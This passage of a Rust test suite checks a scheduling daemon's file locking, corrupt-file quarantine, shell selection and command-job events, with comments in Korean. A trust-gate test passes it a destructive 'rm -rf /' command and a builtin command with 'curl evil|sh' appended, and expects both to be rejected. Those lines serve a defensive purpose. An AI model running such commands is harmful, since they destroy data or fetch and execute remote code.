                        let _lock = ScheduleFileLock::acquire(&path).expect("writer 잠금");
                        let mut root: serde_json::Value =
                            serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
                        root["jobs"].as_array_mut().unwrap().push(json!({
                            "id": format!("w{w}-{i}"), "action": "push", "via_queue": true,
                            "to": "master", "text": "x", "every_minutes": 60}));
                        assert!(write_schedule_atomic(&path, &root), "원자쓰기 실패");
                        std::thread::yield_now();
                    }
                })
            })
            .collect();
        for w in writers {
            w.join().unwrap();
        }
        stop.store(true, std::sync::atomic::Ordering::Relaxed);
        let reads = reader.join().unwrap();
        assert!(reads > 0, "reader 가 한 번도 읽지 못했다");
        assert_eq!(bad_reads.load(std::sync::atomic::Ordering::Relaxed), 0,
            "reader 가 파싱 불가한(찢긴) schedule.json 을 봤다");
        let root: serde_json::Value =
            serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
        assert_eq!(root["jobs"].as_array().unwrap().len(), WRITERS * ADDS,
            "잠금 아래의 추가가 다른 writer 의 치환에 덮여 사라졌다");
        // 잠금 디렉터리는 전부 해제됐고 tmp 잔재도 없다.
        assert!(!ScheduleFileLock::lock_dir_for(&path).exists(), "잠금이 해제되지 않았다");
        let leftovers: Vec<_> = std::fs::read_dir(&dir).unwrap()
            .filter_map(|e| e.ok())
            .filter(|e| e.file_name().to_string_lossy().ends_with(".tmp"))
            .collect();
        assert!(leftovers.is_empty(), "tmp 잔재: {leftovers:?}");
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// ★(성찰 A11) 핫리로드(쓰기 모드)는 잠금을 **기다리고**, 읽기 전용 로더는 잠금 아래에서도
    /// **기다리지 않는다**(CQS) — 그리고 읽기 전용은 파일을 바꾸지 않는다(구 표현 그대로).
    #[test]
    fn hot_reload_waits_for_the_writer_lock_but_read_only_never_does_and_never_writes() {
        let dir = sched_dir("cqs");
        let path = dir.join("schedule.json");
        let legacy = r#"{"jobs": [{"id": "j", "action": "push", "via_queue": true, "to": "master",
            "text": "x", "every_minutes": 60}]}"#;
        std::fs::write(&path, legacy).unwrap();
        // 검체가 잠금을 쥔다(= CLI 가 쓰는 중).
        let held = ScheduleFileLock::acquire(&path).expect("잠금");
        // 읽기 전용: 즉시 돌아오고 파일은 바이트 동일.
        let t0 = std::time::Instant::now();
        let jobs = load_jobs_at(&path, LoadMode::ReadOnly);
        assert_eq!(jobs.len(), 1);
        assert!(t0.elapsed() < Duration::from_millis(500), "읽기 전용 로더가 잠금을 기다렸다");
        assert_eq!(std::fs::read_to_string(&path).unwrap(), legacy, "읽기 전용 로더가 파일을 바꿨다");
        // 쓰기 모드: 잠금이 풀릴 때까지 기다린다(그 사이 파일 무접촉).
        let (tx, rx) = std::sync::mpsc::channel();
        let p2 = path.clone();
        let hot = std::thread::spawn(move || {
            let jobs = load_jobs_at(&p2, LoadMode::HotReload);
            tx.send(()).unwrap();
            jobs
        });
        assert!(rx.recv_timeout(Duration::from_millis(300)).is_err(), "핫리로드가 잠금을 기다리지 않았다");
        assert_eq!(std::fs::read_to_string(&path).unwrap(), legacy, "잠금 보유 중에 파일이 바뀌었다");
        drop(held);
        rx.recv_timeout(Duration::from_secs(5)).expect("잠금 해제 뒤 핫리로드가 끝나야 한다");
        let jobs = hot.join().unwrap();
        // WS1 · RULINGS JX1: the tick also puts back the fixed self-repair job this valid file lacks (it was
        // `assert_eq!(jobs.len(), 1)` before JX1) — in the same one write as the canonical form.
        let ids: Vec<&str> = jobs.iter().map(|j| j.id.as_str()).collect();
        assert_eq!(ids, vec!["j", REPAIR_JOB_ID]);
        // 잠금 아래에서 정규형으로 접혔다(triage X8 의 되쓰기는 유지된다 — 단일 writer 자리에서).
        let root: serde_json::Value =
            serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
        assert_eq!(root["jobs"][0]["action"], json!(ACTION_PUSH_QUEUED));
        assert_eq!(root["jobs"][1], builtin_jobs().into_iter().find(|b| b["id"] == REPAIR_JOB_ID).unwrap());
        assert!(!ScheduleFileLock::lock_dir_for(&path).exists());
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// ★(성찰 A11 ⓒ) 손상 격리 뒤 **같은 틱에서** builtin 이 복구된다 — 종전에는 재기동까지 전
    /// builtin(phoenix·learn·cycle·formation·promote) 이 침묵했다. 읽기 전용 로더는 격리하지 않는다.
    #[test]
    fn corrupt_schedule_is_quarantined_and_builtins_return_in_the_same_tick() {
        let dir = sched_dir("corrupt");
        let path = dir.join("schedule.json");
        std::fs::write(&path, b"{ this is not valid json ]").unwrap();
        // 읽기 전용: 격리하지 않는다(rename 은 쓰기다).
        assert!(load_jobs_at(&path, LoadMode::ReadOnly).is_empty());
        assert!(path.exists(), "읽기 전용 로더가 손상본을 격리(rename)했다");
        // 핫리로드: 격리 + 같은 호출에서 builtin 복구.
        let jobs = load_jobs_at(&path, LoadMode::HotReload);
        let quarantined = std::fs::read_dir(&dir).unwrap()
            .filter_map(|e| e.ok())
            .any(|e| e.file_name().to_string_lossy().contains(".corrupt-"));
        assert!(quarantined, "손상본이 격리되지 않았다");
        let builtin_ids: Vec<&str> = jobs.iter().map(|j| j.id.as_str()).collect();
        let expected: Vec<String> = builtin_jobs()
            .iter()
            .filter_map(|j| j["id"].as_str().map(str::to_string))
            .collect();
        assert!(!expected.is_empty());
        for id in &expected {
            assert!(builtin_ids.contains(&id.as_str()), "같은 틱 복구에 builtin {id} 가 없다: {builtin_ids:?}");
        }
        let root: serde_json::Value =
            serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
        assert!(root["jobs"].as_array().unwrap().len() >= expected.len());
        assert!(!ScheduleFileLock::lock_dir_for(&path).exists());
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// 죽은 보유자의 잠금(부패 mtime)은 깨고 진입한다 · 살아있는 잠금은 대기 상한에서 `None`.
    #[test]
    fn stale_schedule_lock_is_broken_and_live_lock_times_out() {
        let dir = sched_dir("stale");
        let path = dir.join("schedule.json");
        let lock_dir = ScheduleFileLock::lock_dir_for(&path);
        std::fs::create_dir(&lock_dir).unwrap();
        std::thread::sleep(Duration::from_millis(30));
        // 부패 상한 10ms → 30ms 된 잠금은 깨진다.
        let got = ScheduleFileLock::acquire_with(&path, Duration::from_millis(200), Duration::from_millis(10));
        assert!(got.is_some(), "부패 잠금을 깨지 못했다");
        // 살아있는(방금 만든) 잠금은 대기 상한 안에 못 잡는다 — 잠금 없이 쓰는 경로는 없다.
        let again = ScheduleFileLock::acquire_with(&path, Duration::from_millis(100), Duration::from_secs(30));
        assert!(again.is_none(), "살아있는 잠금을 뚫었다");
        drop(got);
        assert!(!lock_dir.exists());
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// ★(0.14.31 · 성찰 확인 · blocking) **CLI 가 남긴 부패 잠금에서 데몬 acquire 가 유계로 끝난다.**
    ///
    /// 【무엇이 틀렸었나】 부패 갈래가 `remove_dir`(비재귀) + `continue` 였다. CLI 잠금
    /// (`cys.rs::acquire_schedule_lock`)은 `create_dir` **직후 잠금 디렉터리 안**에 owner 파일을
    /// 쓴다 — 그 창에서 `cys schedule add|rm` 이 SIGKILL 되면 **비어 있지 않은** 잠금이 남는다.
    /// 부패 문턱을 넘긴 뒤 데몬이 들어오면 `remove_dir` 는 ENOTEMPTY 로 실패하고, mtime 이 그대로라
    /// `stale_now` 는 계속 참이며, `continue` 가 deadline 검사와 sleep 을 건너뛰어 **함수가 절대
    /// 반환하지 않는다**. 이 함수는 `ensure_builtin_jobs()` 로 accept 루프 **이전**에 동기로 불리므로
    /// 데몬이 소켓을 한 번도 받지 않고 코어 하나를 100% 태운다(부트체인 전손).
    ///
    /// 【검체 형상】 종전 검체(`stale_schedule_lock_is_broken_and_live_lock_times_out`)는 **빈**
    /// 잠금만 만들어 이 교차 시나리오가 검체 밖이었다. 여기서는 CLI 가 남기는 실제 형상(owner 파일이
    /// 든 잠금)을 만들고 ① 유계 종료 ② 실제 회수를 잰다. 무한 스핀 회귀 시 검체가 **함께 멎지
    /// 않도록** 별도 스레드 + `recv_timeout` 으로 잰다(하네스 정지 방지).
    #[test]
    fn corrupt_nonempty_schedule_lock_left_by_the_cli_is_reclaimed_within_the_deadline() {
        let dir = sched_dir("corrupt-lock");
        let path = dir.join("schedule.json");
        let lock_dir = ScheduleFileLock::lock_dir_for(&path);
        std::fs::create_dir_all(&lock_dir).unwrap();
        // CLI 가 남기는 실제 형상 — 잠금 디렉터리 **안**의 owner 파일(cys.rs:5270).
        std::fs::write(lock_dir.join("owner"), "4242\n").unwrap();
        std::thread::sleep(Duration::from_millis(30));
        let (tx, rx) = std::sync::mpsc::channel();
        let p2 = path.clone();
        std::thread::spawn(move || {
            let got = ScheduleFileLock::acquire_with(
                &p2,
                Duration::from_millis(200),
                Duration::from_millis(10),
            );
            let _ = tx.send(got);
        });
        let got = rx
            .recv_timeout(Duration::from_secs(5))
            .expect("부패(비어 있지 않은) 잠금에서 acquire 가 유계로 끝나지 않았다 — 무한 스핀");
        assert!(
            got.is_some(),
            "CLI 가 남긴 owner 든 잠금을 데몬이 회수하지 못했다(두 writer 의 비대칭)"
        );
        drop(got);
        assert!(!lock_dir.exists(), "해제가 잠금을 남겼다");
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// ★(0.14.31 · 성찰 확인 · blocking) **회수가 지속 실패해도 유계다** — 회수 실패의 귀결은
    /// 유계 대기 뒤 `None`(쓰기 포기 = 막는 방향)이지 무한 대기가 아니다.
    ///
    /// 【형상】 회수가 **반드시** 실패하는 잠금을 만든다: 잠금 디렉터리 안에 항목을 두고 그
    /// 디렉터리를 읽기 전용(0o555)으로 만든다 — 안의 항목을 지울 수 없으므로 `remove_dir` 도
    /// `remove_dir_all` 도 실패한다(Windows 의 sharing violation 과 같은 자리 · 그쪽은 이식성
    /// 있게 만들 수 없어 권한으로 대신한다 · `#[cfg(unix)]`).
    ///
    /// 【무엇을 가르는가】 종전 갈래(`remove_dir` + `continue`)는 deadline 을 **한 번도** 검사하지
    /// 않으므로 여기서 영원히 돈다(개정 전 소스에서 이 검체는 recv_timeout 으로 붉다). 개정 뒤에는
    /// 대기 상한을 지나 `None` 이다. 무한 스핀 회귀 시 검체가 함께 멎지 않도록 별도 스레드로 잰다.
    #[cfg(unix)]
    #[test]
    fn schedule_lock_deadline_is_checked_even_when_stale_reclaim_keeps_failing() {
        use std::os::unix::fs::PermissionsExt;
        let dir = sched_dir("noreclaim");
        let path = dir.join("schedule.json");
        let lock_dir = ScheduleFileLock::lock_dir_for(&path);
        std::fs::create_dir_all(lock_dir.join("inner")).unwrap();
        let mut perm = std::fs::metadata(&lock_dir).unwrap().permissions();
        perm.set_mode(0o555); // 안의 항목을 지울 수 없다 = 회수는 반드시 실패한다
        std::fs::set_permissions(&lock_dir, perm).unwrap();
        if std::fs::remove_dir(lock_dir.join("inner")).is_ok() {
            // 권한이 무의미한 실행(root 등) — 이 파일계에서는 '회수 실패' 를 만들 수 없다.
            let mut perm = std::fs::metadata(&lock_dir).unwrap().permissions();
            perm.set_mode(0o755);
            let _ = std::fs::set_permissions(&lock_dir, perm);
            let _ = std::fs::remove_dir_all(&dir);
            eprintln!("skip: 회수 실패를 만들 수 없는 실행 환경(root?) — 측정 불가");
            return;
        }
        let (tx, rx) = std::sync::mpsc::channel();
        let p2 = path.clone();
        std::thread::spawn(move || {
            let t0 = std::time::Instant::now();
            let got = ScheduleFileLock::acquire_with(
                &p2,
                Duration::from_millis(120),
                Duration::from_millis(0),
            );
            let _ = tx.send((got.is_some(), t0.elapsed()));
        });
        let (acquired, took) = rx
            .recv_timeout(Duration::from_secs(5))
            .expect("회수가 계속 실패하는 잠금에서 acquire 가 반환하지 않았다 — 무한 스핀(부트 정지)");
        assert!(!acquired, "회수하지 못한 잠금을 쥐었다고 보고했다(상호 배제 붕괴)");
        assert!(took < Duration::from_secs(5), "대기 상한(120ms)을 크게 넘겼다: {took:?}");
        let mut perm = std::fs::metadata(&lock_dir).unwrap().permissions();
        perm.set_mode(0o755);
        let _ = std::fs::set_permissions(&lock_dir, perm);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn corrupt_persistence_is_quarantined_not_silently_dropped() {
        // 회귀 가드 (W0-3): 존재하나 파싱 불가한 영속 파일은 조용히 기본값으로 대체되지 않고
        // 손상본이 <name>.corrupt-<epoch>로 격리돼야 한다(24/365 데몬의 하트비트·fire-state
        // 무음 소실 차단 — 헌장 복원 불변식). schedule_path()는 pack_dir 고정이라 핵심
        // 격리 동작인 quarantine_corrupt를 직접 검증한다.
        use std::io::Write;
        let dir = std::env::temp_dir().join(format!(
            "cys-sched-corrupt-{}-{}",
            std::process::id(),
            now_epoch().to_bits()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        let p = dir.join("schedule.json");
        std::fs::File::create(&p)
            .unwrap()
            .write_all(b"{ this is not valid json ]")
            .unwrap();
        let backup = quarantine_corrupt(&p).expect("손상 파일은 격리(rename)돼야 한다");
        assert!(backup.exists(), "격리 백업 파일이 존재해야 한다(데이터 보존)");
        assert!(!p.exists(), "원본 손상 파일은 이동돼 자리에 남지 않아야 한다");
        assert!(
            backup.file_name().unwrap().to_string_lossy().contains(".corrupt-"),
            "백업 이름에 .corrupt- 표식이 있어야 한다"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn schedule_state_is_versioned_and_additive() {
        // schema_version 도입은 추가-전용 — 구파일(필드 부재)도 default 0으로 로드돼야 하고
        // (마이그레이션 호환), 신규 직렬화는 현재 버전을 실어야 한다.
        let old: ScheduleState =
            serde_json::from_str(r#"{"last_fired":{"j":5}}"#).expect("구파일도 로드돼야 함");
        assert_eq!(old.schema_version, 0, "구파일은 schema_version 0으로 로드(추가-전용)");
        assert_eq!(old.last_fired.get("j"), Some(&5));
        let mut s = ScheduleState::default();
        s.schema_version = SCHEDULE_STATE_VERSION;
        let json = serde_json::to_string(&s).unwrap();
        assert!(json.contains("schema_version"), "직렬화는 schema_version을 실어야 한다");
        let back: ScheduleState = serde_json::from_str(&json).unwrap();
        assert_eq!(back.schema_version, SCHEDULE_STATE_VERSION);
    }

    #[test]
    fn command_shell_matches_platform() {
        // 회귀 가드: fire_command가 sh -c 하드코딩이면 Windows에서 항상 NotFound로
        // 실패한다. default_shell/create_surface와 동일하게 플랫폼별로 분기해야 한다.
        let (shell, flag) = command_shell();
        #[cfg(windows)]
        {
            // 동봉 bash 탐지 시 (절대경로,-c) · 미탐지 시에만 (cmd,/C) 폴백.
            if flag == "-c" {
                assert!(
                    shell.to_ascii_lowercase().ends_with("bash.exe"),
                    "-c 플래그는 bash 승격 경로에서만 나온다 — got: {shell}"
                );
            } else {
                assert_eq!(shell, "cmd");
                assert_eq!(flag, "/C");
            }
        }
        #[cfg(not(windows))]
        {
            assert_eq!(shell, "sh");
            assert_eq!(flag, "-c");
        }
    }

    /// ★핀(v0.13.22 백포트): Windows 셸 선택의 순수 코어 — 동봉 bash.exe 가 있으면 그 절대경로를
    /// 고르고(후보 순서 우선), 없으면 None(→ command_shell 이 cmd 폴백). 파일시스템만 보는 순수
    /// 함수라 어느 OS 에서도 결정론으로 검증된다(윈도우 실기 없이 결함 재발을 잡는 유일한 핀).
    #[test]
    fn resolve_bash_picks_bundled_and_falls_back_when_absent() {
        let root = std::env::temp_dir().join(format!(
            "cys-sched-bash-{}-{}",
            std::process::id(),
            now_epoch().to_bits()
        ));
        let miss = root.join("git").join("cmd"); // bash.exe 없는 후보
        let hit = root.join("git").join("bin"); // PortableGit 본진
        let hit2 = root.join("git").join("usr").join("bin");
        for d in [&miss, &hit, &hit2] {
            std::fs::create_dir_all(d).unwrap();
        }
        // 부재: 후보가 전부 비면 폴백(None)이어야 한다 — 없는 bash 를 강제 선택하면 전 잡이 spawn 실패.
        assert_eq!(
            resolve_bash_in(vec![miss.clone(), hit.clone()]),
            None,
            "bash.exe 부재 후보만 있으면 None(cmd 폴백)"
        );
        std::fs::write(hit.join("bash.exe"), b"stub").unwrap();
        std::fs::write(hit2.join("bash.exe"), b"stub").unwrap();
        assert_eq!(
            resolve_bash_in(vec![miss.clone(), hit.clone(), hit2.clone()]),
            Some(hit.join("bash.exe")),
            "실재하는 첫 후보를 절대경로로 선택(후보 순서 = 우선순위)"
        );
        // 빈 후보 목록(runtime 비동봉 설치)도 안전하게 None.
        assert_eq!(resolve_bash_in(Vec::new()), None);
        let _ = std::fs::remove_dir_all(&root);
    }

    /// ★핀: 스케줄 발화 자식 env — 동봉 runtime PATH 선두 주입 + (Windows bash 비로그인 셸용)
    /// HOME 보정. 종전엔 둘 다 없어 데몬 PATH 로는 python3/printf 를 못 찾고 `${HOME}` 도 붕괴했다.
    #[test]
    fn spawn_env_injects_runtime_path_and_backfills_home() {
        let exe_dir = std::env::temp_dir().join(format!(
            "cys-sched-env-{}-{}",
            std::process::id(),
            now_epoch().to_bits()
        ));
        std::fs::create_dir_all(&exe_dir).unwrap();
        let pairs = cys::spawn_env_pairs(&exe_dir, "/usr/bin:/bin", Some("/Users/user"), None);
        let path = pairs
            .iter()
            .find(|(k, _)| k == "PATH")
            .map(|(_, v)| v.clone())
            .expect("PATH 주입 쌍이 있어야 한다(office-bridge·auto-restore 동일 SOT)");
        assert!(
            path.starts_with(&exe_dir.to_string_lossy().to_string()),
            "동봉 바이너리 폴더가 PATH 선두여야 한다 — got: {path}"
        );
        assert!(path.contains("/usr/bin"), "기존 PATH 는 보존돼야 한다 — got: {path}");
        assert!(
            !pairs.iter().any(|(k, _)| k == "HOME"),
            "HOME 이 이미 있으면 무접촉(unix 무변경 보장)"
        );
        // HOME 부재(Windows bash -c 비로그인 셸) → USERPROFILE 로 보정.
        let win = cys::spawn_env_pairs(&exe_dir, "/usr/bin", None, Some("C:\\Users\\x"));
        assert_eq!(
            win.iter().find(|(k, _)| k == "HOME").map(|(_, v)| v.as_str()),
            Some("C:\\Users\\x"),
            "HOME 미설정이면 ${{HOME}} 전개가 붕괴한다 — USERPROFILE 로 채워야 한다"
        );
        // 빈 문자열 USERPROFILE 은 보정 근거가 못 된다(빈 HOME 을 심으면 경로가 더 나빠진다).
        let neither = cys::spawn_env_pairs(&exe_dir, "/usr/bin", None, Some(""));
        assert!(!neither.iter().any(|(k, _)| k == "HOME"));
        let _ = std::fs::remove_dir_all(&exe_dir);
    }

    /// ★핀: command 잡이 exit≠0 로 끝나면 command_done **에 더해** schedule.error 가 발행돼야 한다.
    /// 종전엔 Ok 로 삼켜 schedule.fired 만 나갔다 — 잡이 매 주기 실패해도 이벤트상 '성공'
    /// 이라 무음 고장이었다(윈도우 잡 전멸을 이벤트로는 볼 수 없던 이유).
    #[tokio::test(flavor = "current_thread")]
    async fn failing_command_job_publishes_schedule_error() {
        let daemon = test_daemon();
        let mut j = job(None, &[]);
        j.id = "failing-cmd".into();
        j.action = "command".into();
        j.command = Some("exit 3".into());
        fire(Arc::clone(&daemon), j).await;
        let events = daemon.bus.replay_after(0);
        let named = |n: &str| {
            events
                .iter()
                .find(|e| e["name"].as_str() == Some(n))
                .cloned()
        };
        let done = named("schedule.command_done").expect("command_done 은 종전대로 발행(무회귀)");
        assert_eq!(done["payload"]["exit"].as_i64(), Some(3));
        let err = named("schedule.error").expect("exit≠0 은 schedule.error 로 표면화돼야 한다");
        assert_eq!(err["payload"]["job_id"].as_str(), Some("failing-cmd"));
        let msg = err["payload"]["error"].as_str().unwrap_or("");
        assert!(msg.contains('3'), "에러에 exit code 가 실려야 한다 — got: {msg}");
        assert!(
            named("schedule.fired").is_none(),
            "실패 발화가 fired 로도 보고되면 모니터링이 모순된다"
        );
    }

    /// ★R2 codex medium 핀: 폴백 경고 재발행 판정 — bash 승격(-c)이면 절대 발행하지 않고,
    /// cmd 폴백(/C)은 미발행 또는 1시간 경과 시에만 재발행(스팸 없이 무음도 없는 유계 재발행).
    #[test]
    fn fallback_warning_is_throttled_not_once() {
        // bash 승격 경로 — 어떤 시각에도 경고 없음
        assert!(!should_warn_fallback("-c", 0, 10_000));
        assert!(!should_warn_fallback("-c", 5_000, 10_000));
        // cmd 폴백 — 최초(미발행)는 발행
        assert!(should_warn_fallback("/C", 0, 10_000));
        // 직전 발행 후 1시간 미만 — 억제 (스팸 차단)
        assert!(!should_warn_fallback("/C", 10_000, 10_000 + 3_599));
        // 1시간 경과 — 재발행 (종전 AtomicBool 1회 방식은 여기서 영구 무음으로 회귀했다)
        assert!(should_warn_fallback("/C", 10_000, 10_000 + 3_600));
    }

    /// ★T-0147-2 §1-B N6b 핀(순수부): stdout 토큰 파싱 — 정상·중복·미지 거부·상한·문법.
    #[test]
    fn gate_signals_from_stdout_allowlists_and_dedupes() {
        // 정상 1건 — 요약 줄 안에 섞여 있어도 토큰만 뽑는다.
        assert_eq!(
            gate_signals_from_stdout("gate ok nodes=4 gate_signal=state_unwritable lane=base"),
            vec!["state_unwritable".to_string()]
        );
        // 여러 줄·중복 → 1건
        assert_eq!(
            gate_signals_from_stdout(
                "gate_signal=state_unwritable\n다른 줄\ngate_signal=state_unwritable\n"
            ),
            vec!["state_unwritable".to_string()]
        );
        // 미지 토큰 거부(deny-by-default) — stdout 은 신뢰 경계 밖이다.
        assert!(gate_signals_from_stdout("gate_signal=rm_rf_root").is_empty());
        assert!(gate_signals_from_stdout("gate_signal=state_unwritable_extra").is_empty());
        assert!(gate_signals_from_stdout("gate_signal=STATE_UNWRITABLE").is_empty(), "소문자만");
        assert!(gate_signals_from_stdout("gate_signal=").is_empty(), "빈 name 거부");
        assert!(gate_signals_from_stdout("gate_signal= state_unwritable").is_empty());
        // 길이 초과(>40)는 절단이 아니라 거부
        assert!(gate_signals_from_stdout(&format!("gate_signal={}", "a".repeat(41))).is_empty());
        // 토큰 없는 평범한 stdout
        assert!(gate_signals_from_stdout("게이트 정상 종료\n").is_empty());
        // 상한 4 — 현재 allowlist 가 1종이라 dedupe 로 이미 1건이지만, 상한 상수가 살아있음을
        // 계약으로 남긴다(allowlist 확장 시 여기가 폭주 방지선).
        let flood = "gate_signal=state_unwritable ".repeat(50);
        assert!(gate_signals_from_stdout(&flood).len() <= 4);
    }

    /// ★T-0147-2 §1-B N6b 핀(배선): stdout 토큰을 내는 command 잡 → `gate.state_unwritable`
    /// 이벤트 발행. 데몬이 state 를 못 쓰는 게이트의 유일한 목격자가 된다.
    #[tokio::test(flavor = "current_thread")]
    async fn command_job_stdout_token_publishes_gate_signal_event() {
        let daemon = test_daemon();
        let mut j = job(None, &[]);
        j.id = "gate-signal-cmd".into();
        j.action = "command".into();
        // echo 는 sh/cmd 양쪽에서 동일하게 동작한다(플랫폼 무관 핀).
        j.command = Some("echo gate_signal=state_unwritable".into());
        fire(Arc::clone(&daemon), j).await;
        let events = daemon.bus.replay_after(0);
        let sig = events
            .iter()
            .find(|e| e["name"].as_str() == Some("gate.state_unwritable"))
            .expect("stdout 토큰은 gate.* 이벤트로 승격돼야 한다");
        assert_eq!(sig["payload"]["job_id"].as_str(), Some("gate-signal-cmd"));
        assert_eq!(sig["payload"]["signal"].as_str(), Some("state_unwritable"));
        // 무회귀: 기존 command_done·fired 는 그대로.
        let has = |n: &str| events.iter().any(|e| e["name"].as_str() == Some(n));
        assert!(has("schedule.command_done") && has("schedule.fired"));
        // CC 배지 축에도 흡수됐는지(state 외부 oracle 의 사람이 보는 표면).
        let badges = crate::alerts::gate_signal_badges(now_epoch());
        assert!(
            badges.iter().any(|b| b.key == "signal/gate.state_unwritable"
                && b.severity == "critical"),
            "게이트 신호는 critical 배지로 노출돼야 한다"
        );
    }

    /// 대칭 핀: 토큰 없는 평범한 command 잡은 gate.* 를 만들지 않는다(오염 0).
    #[tokio::test(flavor = "current_thread")]
    async fn command_job_without_token_publishes_no_gate_signal() {
        let daemon = test_daemon();
        let mut j = job(None, &[]);
        j.id = "plain-cmd".into();
        j.action = "command".into();
        j.command = Some("echo hello".into());
        fire(Arc::clone(&daemon), j).await;
        let events = daemon.bus.replay_after(0);
        assert!(
            !events
                .iter()
                .any(|e| e["name"].as_str().is_some_and(|n| n.starts_with("gate."))),
            "토큰 없는 stdout 이 gate.* 를 만들면 이벤트 공간이 오염된다"
        );
    }

    #[tokio::test(flavor = "current_thread")]
    async fn successful_command_job_still_reports_fired() {
        // 대칭 확인(성공 경로 무변경): exit 0 은 command_done + fired, error 없음.
        let daemon = test_daemon();
        let mut j = job(None, &[]);
        j.id = "ok-cmd".into();
        j.action = "command".into();
        j.command = Some("exit 0".into());
        fire(Arc::clone(&daemon), j).await;
        let events = daemon.bus.replay_after(0);
        let has = |n: &str| events.iter().any(|e| e["name"].as_str() == Some(n));
        assert!(has("schedule.command_done") && has("schedule.fired"));
        assert!(!has("schedule.error"), "성공 경로에 error 가 새로 생기면 회귀다");
    }

    #[test]
    fn command_shell_actually_spawns_on_this_platform() {
        // 선택된 셸이 실제로 현재 플랫폼에서 spawn되는지 확인 — 잘못된 셸명이면
        // ErrorKind::NotFound로 실패한다. (Windows CI에서 cmd, 그 외에서 sh 검증)
        let (shell, flag) = command_shell();
        let out = std::process::Command::new(shell)
            .arg(flag)
            .arg("echo cys")
            .output()
            .expect("command_shell() must select a shell present on this platform");
        assert!(out.status.success());
        assert!(String::from_utf8_lossy(&out.stdout).contains("cys"));
    }

    // R-CLI-4: 코드 소유 built-in text_command만 무승인 신뢰, 임의·변조 명령은 승인 게이트 대상.
    #[test]
    fn builtin_text_commands_are_trusted_others_gated() {
        for j in builtin_jobs() {
            if let Some(cmd) = j.get("text_command").and_then(|v| v.as_str()) {
                assert!(
                    is_trusted_builtin_text_command(cmd),
                    "built-in text_command이 신뢰되지 않음: {cmd}"
                );
            }
        }
        // 임의 명령은 built-in 아님 → 승인 게이트 대상.
        assert!(
            !is_trusted_builtin_text_command("rm -rf / --no-preserve-root"),
            "임의 명령이 built-in으로 신뢰됨"
        );
        // built-in을 변조(뒤에 명령 추가)하면 더는 신뢰 안 함.
        let base = builtin_jobs()[0]["text_command"].as_str().unwrap().to_string();
        assert!(
            !is_trusted_builtin_text_command(&format!("{base} ; curl evil|sh")),
            "변조된 built-in이 신뢰됨"
        );
    }

    // ═══════ ★(0.14.31 · WP-3 B) CSO alert inbox 60분 점검 잡 · via_queue 계약 ═══════

    /// ★신규 builtin 잡의 계약 핀. **버전 범프 없이** append 되고, 이 잡만 `via_queue` 다.
    ///
    /// 왜 `via_queue` 인가: 스케줄 push 는 `fire_push`→`inject` 로 큐를 **우회**한다(§8 명시).
    /// CSO 앞 정기 점검이 그 경로를 타면 초안·alt-screen·승인대기·빈 좌석·pause 게이트를 전부
    /// 건너뛰고 좌석에 글자를 꽂는다 — 그것이 부트체인 치명위험 ①(폭주)의 정확한 형상이다.
    #[test]
    fn alert_inbox_job_is_queue_routed_and_added_without_version_bump() {
        let mut jobs: Vec<serde_json::Value> = Vec::new();
        let (changed, conflicts, _) = apply_builtin_jobs(&mut jobs);
        assert!(changed && conflicts.is_empty());
        let j = jobs
            .iter()
            .find(|j| j["id"].as_str() == Some("cso-alert-inbox-check-60m"))
            .expect("WP-3 B 60분 점검 잡 부재")
            .clone();
        assert_eq!(j["every_minutes"].as_u64(), Some(60), "정본 '정기 60분 점검'");
        // ★(리뷰 R1 · codex blocking) **강등 안전**: 이 잡의 action 은 구 데몬이 **모르는** 이름이다.
        //   `action:"push"` + `via_queue` 로만 표현하면 구 데몬(롤백)이 미지 필드를 무시하고
        //   직접 주입한다 — 초안·승인 화면에 글자와 Return 이 꽂힌다.
        assert_eq!(j["action"].as_str(), Some(ACTION_PUSH_QUEUED), "큐 경유가 계약인 push 레인");
        assert!(
            !LEGACY_ACTIONS.contains(&j["action"].as_str().unwrap()),
            "구 데몬이 아는 action 이면 강등 시 게이트 없이 주입된다"
        );
        assert_eq!(j["to"].as_str(), Some("cso"));
        assert_eq!(j["if_absent"].as_str(), Some("skip"), "좌석 부재는 에러가 아니다");
        assert_eq!(j["via_queue"].as_bool(), Some(true), "이 잡만 큐 경유(게이트 통과)");
        assert_eq!(j["base_only"].as_bool(), None, "부서 데몬도 자기 CSO 를 점검한다(base 전용 아님)");
        // ★범프 금지 — 신규 id 는 버전 무관 append 다(범프는 기존 builtin 을 코드 정의로 통째
        //   교체해 운영자 수기 편집을 무언 소실시킨다).
        assert_eq!(BUILTIN_JOBS_VERSION, 2, "신규 잡 추가로 버전을 올리지 않았다");
        assert_eq!(j["_builtin_version"].as_u64(), Some(BUILTIN_JOBS_VERSION));
        // 재실행 무접촉(중복 0) — add-if-missing 멱등.
        let (c2, _, _) = apply_builtin_jobs(&mut jobs);
        assert!(!c2, "동버전 재실행은 무접촉");
        assert_eq!(
            jobs.iter().filter(|j| j["id"].as_str() == Some("cso-alert-inbox-check-60m")).count(),
            1,
            "재실행에도 중복 생성 0"
        );
        // ★다른 builtin 잡은 **하나도** via_queue 가 아니다(기존 잡 무회귀 — 직접 주입 의미 보존).
        for other in jobs.iter().filter(|x| x["id"].as_str() != Some("cso-alert-inbox-check-60m")) {
            assert!(
                other.get("via_queue").is_none(),
                "{} 에 via_queue 가 붙었다(기존 잡 의미 변경)",
                other["id"]
            );
        }
        // 문안 계약: 선두 라벨을 스스로 달지 않는다(ensure_machine_label 이 `[schedule <id>]` 를
        // 붙인다) · CSO 를 다시 구독(Monitor)·크론으로 돌려보내지 않는다.
        let text = j["text"].as_str().expect("점검 문안 부재");
        assert!(!text.starts_with('['), "선두 라벨은 데몬이 단다(중복 라벨 금지): {text}");
        assert_eq!(
            ensure_machine_label(text, "cso-alert-inbox-check-60m"),
            format!("[schedule cso-alert-inbox-check-60m] {text}")
        );
        assert!(text.contains("Monitor"), "직접 구독 금지 문구가 있어야 한다");
